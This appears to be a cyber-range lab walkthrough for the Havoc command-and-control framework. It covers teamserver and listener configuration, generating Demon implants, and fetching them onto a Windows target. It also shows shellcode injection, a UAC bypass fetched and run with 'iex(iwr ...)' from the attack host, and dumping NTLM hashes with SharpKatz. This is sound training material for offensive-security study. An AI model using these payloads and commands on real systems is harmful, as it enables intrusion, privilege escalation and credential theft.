## **INTRODUCTION**

Havoc is a modern and malleable post-exploitation command and control framework.

Features of Havoc:

- Intuitive Interface
    
- Multi-Platform
    
- Multi-User
    
- Listener Profiles
    
- Inline C# Execution
    

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM and some tools located in the `/home/rangeadmin/Downloads` folder.

Browser-based access is provided via the web service for GUI and ssh service for web shell.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Kali|192.168.125.50|kali|password|
|Windows|1921.68.125.100|student|890_word777|

For VPN access steps see the Rules section.

## **HAVOC USAGE**

### Teamserver

In this scenario, we already have the Havoc framework installed in the **/opt/Havoc/** directory of the Kali attack box. To start the teamserver we need to be in the teamserver directory on the bash terminal and run the teamserver binary.

```
cd /opt/Havoc/Teamserver/
```

```
./teamserver -h
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/ddc7ba2f_teamserver-h.png)

This provides us with the details required to start the teamserver. We can see that we are to supply a profile that the teamserver will use. There are default profile configurations available in Havoc within the **profiles** directory. We can read the content to understand the configuration requirements for the teamserver.

```
cat ./profiles/http_smb.yoatl
```

The output is as shown:

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/7bf7089c_cat-profile.png)

Some of the configurations include the Teamserver profile, which can be configured to listen on a specific bind address and port. The default configuration is set to Host 0.0.0.0 which binds to all interfaces on the machine and uses port 40056 for the client to connect to, which looks like this:

```
Teamserver {
    Host = "0.0.0.0"
    Port = 40056
}
```

The next configuration is the Operators which allows for the configuration of multiple users accessing the teamserver during an engagement. The default one has 2 users set with their respective passwords and looks like this:

```
Operators {
     user "5pider" {
           Password = "password1234"
     }
     user "Neo" {
           Password = "password1234"
     }
}
```

The next configuration is the Listeners, which is customizable and has configurations such as the HTTP and SMB profiles. Within the HTTP profile, one can set the Name, Hosts, Port, UserAgent, URIs, Headers and Response configurations. Note that in this instance the configuration has been modified at the Hosts and HostBind entry where we have set the IP for the eth0 interface of the Kali attack box [192.168.125.55]. Within the SMB profile, one can set the Name and Pipe-Name. The default configuration looks like this:

```
Listeners {
    Http {
        Name         = "Agent Listener - HTTP/s"
        Hosts        = ["192.168.125.55"] # optional
        HostBind     = "192.168.125.55" # the address where the listener should bind to.
        HostRotation = "random"
        Port         = 443
        Secure       = true
        UserAgent    = "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.110 Safari/537.36"

        Uris = [
            "/funny_cat.gif",
            "/index.php",
            "/test.txt",
            "/helloworld.js"
        ]

 

        Headers = [
            "Content-type: text/plain",
            "X-Havoc: true",
            "X-Havoc-Agent: Demon",
        ]

 

        Response {
            Headers = [
                "Content-type: text/plain",
                "X-IsHavocFramework: true",
            ]
        }
    }


    Smb {
        Name     = "Pivot - Smb"
        PipeName = "demon_pipe"
    }
}
```

The next configuration is the Demon which is the default agent that comes with the Havoc framework currently. The default configuration for the demon uses a Sleep of 2 seconds between callbacks and Injects into the 32bit and 64bit Werfault processes and looks like this:

```
Demon {

    Sleep = 2
    Injection {
        Spawn64 = "C:\\Windows\\System32\\Werfault.exe"
        Spawn32 = "C:\\Windows\\SysWOW64\\Werfault.exe"
    }

}
```

With the understanding of how to configure the profile we can start the teamserver using the following command:

```
sudo ./teamserver server --profile ./profiles/http_smb.yoatl
```

The output is as shown:

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/7828ecee_teamserver-server.png)

We can see that the teamserver starts up with the HTTP and SMB listeners that were in the profile we selected.

### **CLIENT**

With the teamserver up and running we can now connect to it. To do so we need to use the Havoc client that is located in the **/opt/Havoc/Client** directory. Start a new bash terminal session and switch over to the target directory and run the following command to start the client.

```
cd /opt/Havoc/Client
```

```
./Havoc
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/27e205cb_Havoc.png)

This will launch a window where we can supply the details of the server we want to connect to. Clicking on the **New Profile** button will autofill the fields within the connector agent. We need to modify the password field to **password1234** as that is the password set per the profile we are using. With everything set, we can proceed to connect.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/2ef2a6c0_Havoc-login.png)

This will launch the Havoc client dashboard that looks like this:

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/4e237ee9_Havoc-dashboard.png)

On the far right, there is the **Event Viewer** tab that shows us the HTTP and SMB listeners are up and we have connected to the teamserver as the user **5pider**.

### **LISTENERS**

The Havoc framework comes with four types of listeners namely, HTTP, HTTPS, SMB, and External. The HTTP and HTTPS listeners are used to issue tasks through GET requests and receive data back with POST requests. SMB listeners are used to creating peer-to-peer communication that uses named pipes to communicate through a parent agent (Demon in the case of Havoc). Havoc supports custom agents and ExternalC2 by using Teamserver service endpoints. The Service module is for interacting with external services (custom agents, ExternalC2, etc) that can route commands to/from the teamserver.

At the top menu bar, we can click on **View -> Listeners** to view the current running listeners.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/8e8ac616_view-listeners.png)

This will open a new window at the bottom of the dashboard with an interface that allows us to add, remove or edit the current listeners that are there.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/057a71c5_current-listeners.png)

Clicking on the **Agent Listener - HTTP/s** to highlight it and then clicking **Edit** will allow us to make changes to the HTTP listener profile. The configurations that load are those derived from the profile configuration we supplied to the teamserver when starting it like the **Hosts** value should be cleared and a new one added set as the **Host (Bind)** value of **192.168.125.55**.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/0fe4186c_edit-listener.png)

The same fields would be required to be filled out if adding a new HTTP listener if we click the **Add** button.

Likewise, we can have a look at the **SMB** listener profile by clicking on the **Pivot-SMB** profile and clicking **Edit**.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/ca82a442_edit-listener-smb.png)

We can click on **Close** to not make any changes and proceed to create payloads using the available listeners.

### **PAYLOAD**

With the HTTP listener up and running with the necessary profile configurations, we can generate a payload to execute on our target Windows 10 machine.

At the top menu bar, we can click on **Attack -> Payload** to open the Payload generation window.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/f7d3b9ee_payload.png)

The default agent in Havoc is called a Demon. Havoc allows us to create four types of agents, Windows Exe, Windows Dll, Windows Shellcode, and Windows Service Exe.

The agents come with some inbuilt defense evasion tactics like the ability to use indirect syscalls to avoid calling functions from kernel32.dll and ntdll.dll. It also has the ability to use two techniques for encrypting the memory region of the process it is running in to avoid memory scanners when the agent is in sleep mode namely, Ekko and Foliage. When running any process injection techniques we can customize the way the injection would make the function calls for Alloc and Execute where we have the options to use the Win32 API or Native Syscalls.

We can create a Windows Exe payload that uses the HTTP listener (Agent Listener - HTTP/s), then set the architecture to x64 as the target Windows 10 machine is a 64-bit machine. We will leave the Sleep to 2, which means the agent will check in to the server every 2 seconds to check for tasks to be run on the target. We will use the Ekko sleep technique and leave the rest of the injection configurations to the default of using native syscalls that would spawn the Werfault process to inject into.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/17627ac2_payload-gen.png)

With everything set click on **Generate** and a file explorer window will pop up to allow us to save the executable in a directory of our choice. For this scenario, we shall save the executable in the **/home/rangeadmin/Downloads** folder and retain the default name of **demon.exe**. We can click **Save**.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/49696fb4_payload-save.png)

We will get an alert window that tells us the executable has been saved to the Downloads folder.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/579b758b_payload-generatedf.png)

Click on **OK** to complete the payload generation process.

We have to get the payload over to the Windows 10 target box. To achieve this we can serve the payload over a Python HTTP server for us to download on the target. In a terminal window, switch to the Downloads directory where the executable is saved.

```
cd Downloads
```

```
ls
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/7ea565ac_cd-downloads.png)

Next, we shall start an HTTP server on port 8080 using the following command:

```
python3 -m http.server 8080
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/3536819b_python-http-server.png)

With the executable ready on the server, we can now switch to the Windows 10 target box and start a Powershell terminal. Click on the Start icon, then type "powershell" and click on the Windows Powershell application.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/eeb2eac8_start-powershell.png)

We can use the Invoke-WebRequest Powershell cmdlet to download the executable to the Desktop of the target machine.

```
cd .\Desktop
```

```
Invoke-WebRequest -URI http://192.168.125.55:8080/demon.exe -OutFile demon.exe
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/da5f0c9b_iwr-download-demon.png)

With the executable successfully transferred to the Windows 10 box, we can now execute it to get a connection back on the Havoc server. From the same Powershell terminal windows we can run the following command to achieve this:

```
.\demon.exe
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/853f067c_execute-demon.png)

> Note: Do not kill or exit the powershell process as we will use it later when using the Havoc modules.

We switch back to the attack box and we should see a new agent has checked in on the Havoc dashboard.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/f8d9668c_agent-checkin.png)

### **AGENTS**

We can now interact with the agent and perform post-exploitation activities. To interact with the agent, right-click on it and select **Interact**. This will open a new window at the bottom half of the Havoc dashboard.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/5e20a0f4_agent-interact.png)![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/0a9b9848_agent-interact2.png)

To get a list of commands and modules we can run through the agent we can use the **help** command.

```
help
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/fd634869_help.png)

We can also use the **help** command to get more information on how to use the other listed commands. We can look at the **sleep** command, for example, to see how to issue the command, the required arguments and example usage:

```
help sleep
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/fb96de1f_help-sleep.png)

Let's dive into some of the inbuilt commands that come with the framework that can assist with host enumeration. The **checkin** command gives information about the current session we have on the target box such as host information, process information of our current session, and OS of the target.

```
checkin
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/e6c5a92c_recon-checkin.png)

The **token getuid** command gets the current user ID from the token of the process we are running as.

```
token getuid
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/8463f74a_recon-tokengetuid.png)

We can also use File Explorer to get be able to browse through files on the target machine. To get the File Explorer window, right-click on the agent -> Explorer -> File Explorer.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/71a9cc19_recon-fileexplorer.png)

This will open a new window at the bottom of the Havoc dashboard that will open in the current working directory of the target machine. We can see the demon.exe file that we saved on the Desktop of the admin user on the Windows 10 target.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/be50f7cb_recon-fileexplorer2.png)

We can browse other directories by using the address bar to navigate to the directory of our choosing. To see the content of the Users directory enter the following path in the address bar:

```
C:\Users
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/696e6abf_recon-fileexplorer3.png)

Then hit the Enter key on your keyboard to load the files and folders of the C:\Users directory.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/dff7a15b_recon-fileexplorer4.png)

Havoc also has the capability of taking screenshots of the target machine. We can simply issue the **screenshot** command in the interact window to achieve this.

```
screenshot
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/d6293803_recon-screenshot.png)

To view the screenshot, on the main menu, click on **View -> Loot**.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/40bbb1b4_recon-screenshot2.png)

This will open a new window at the bottom of the dashboard where you can see the screenshot of the Desktop of the target machine.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/6d7d527a_recon-screenshot3.png)

Havoc allows us to run cmd commands on the target using the **shell** module similar to frameworks like Metasploit. We can run an enumeration command like systeminfo through this module using the following command in the interact window:

```
shell systeminfo
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/a6b7bd61_recon-shell.png)

We can also run the shell command to get the users, groups, and some information on their password metadata using the following command:

```
shell net user %username%
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/f17e9c9b_recon-shell2.png)

The Havoc framework also provides the capability to view the processes running on the Windows 10 target. To use this, right-click on the agent and click on **Explorer -> Process List**

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/2974bf4a_recon-process.png)

This will open a new window at the bottom of the dashboard where you can see all the processes running on the target, which is valuable information if an operator wants to know the token assigned to the process to perform other post-exploitation activities.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/9a31555b_recon-process2.png)

Another command we can use is the **shellcode** command, which injects shellcode into a process that we can access as the current user. To see the arguments required to run this command we can run the following command:

```
help shellcode
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/0a9460f5_shellcode-help.png)

To be able to use the **shellcode** command we need to first have the appropriate payload. Just like we created a payload in exe format, we can generate a shellcode payload with a similar configuration to the exe, that we can use with the **shellcode** command.

Click on **Attack -> Payload** on the main menu. In the **Payload** generation window, change the format to **Windows Shellcode** and the **Sleep Technique** to **Ekko** and click on **Generate**.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/fe26b01a_shellcode-payload.png)

Once again a file explorer will pop up to allow us to save the payload where we can specify the **/home/rangeadmin/Downloads** folder as **demon.bin**. Close the **Payload** generator window and switch to the **Process List** tab and scroll down through the processes running on the target box until you see the **powershell.exe** process running as **PC01\admin**. Right-click on it and copy the Process ID.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/2609affa_powershell-pid.png)

Switch back to the **Interact** tab and run the following command to inject our shellcode payload into the powershell.exe process:

```
shellcode inject x64 7544 /home/rangeadmin/Downloads/demon.bin
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/3ab979b8_shellcode-agent.png)

We should have successfully injected it into the powershell.exe process and spawned a new agent.

Next, we can use the **powershell** command to execute powershell commands on the target box. On the attack box in the **/home/rangeadmin/Downloads** folder, we have a modified UAC Bypass script called **Bypass-UAC.ps1**, that we can use to perform some privilege escalation on the target. The script is set to execute the **demon.exe** payload we saved previously on the desktop of the admin user on the target. Considering the python HTTP server should still be running on port 8080, thus our script is hosted already, we can run the following command to execute the powershell script:

```
powershell iex(iwr -useb http://192.168.125.55:8080/Bypass-UAC.ps1)
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/89ba6fc9_powershell-uac-bypass.png)

We should receive a new agent calling back as the **demon.exe** process. Notice that the new agent icon and ID are **red**. This indicates we successfully escalated privileges on the target.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/737bb2e3_elevated-agent.png)

We can change how we view the agents by clicking on **View -> Sessions -> Graph** from the main menu on the dashboard.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/dd3c499c_agent-view.png)

This will give us a more graphical view of the sessions we have with the one running in higher privileges in red and lightning bolts around it.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/252d254e_graph-view.png)

With our session running in high privilege, we can dump the credentials that are on the target box. Right-click on the agent and click on **Interact**.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/6446745e_interact-elevated.png)

In the new **Interact** tab on the bottom part of the dashboard, we will leverage the **dotnet** command with the **inline-execute** option to run **SharpKatz.exe**, located in the /home/rangeadmin/Downloads/ directory.

Run the following command:

```
dotnet inline-execute /home/rangeadmin/Downloads/SharpKatz.exe logonpasswords
```

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/96a20ba1_dotnet-sharpkatz.png)

Scrolling through the content we see that we have successfully retrieved the NTLM hash of the admin user.

![](https://cdn.cyberranges.com/public/user/634fcfa2c0ce0f00078b6467/6e66fa64_admin-ntlm.png)

### **CONCLUSION**

This brings us to the end of this scenario where we have gone through how to configure and use the Havoc Framework for post-exploitation activity.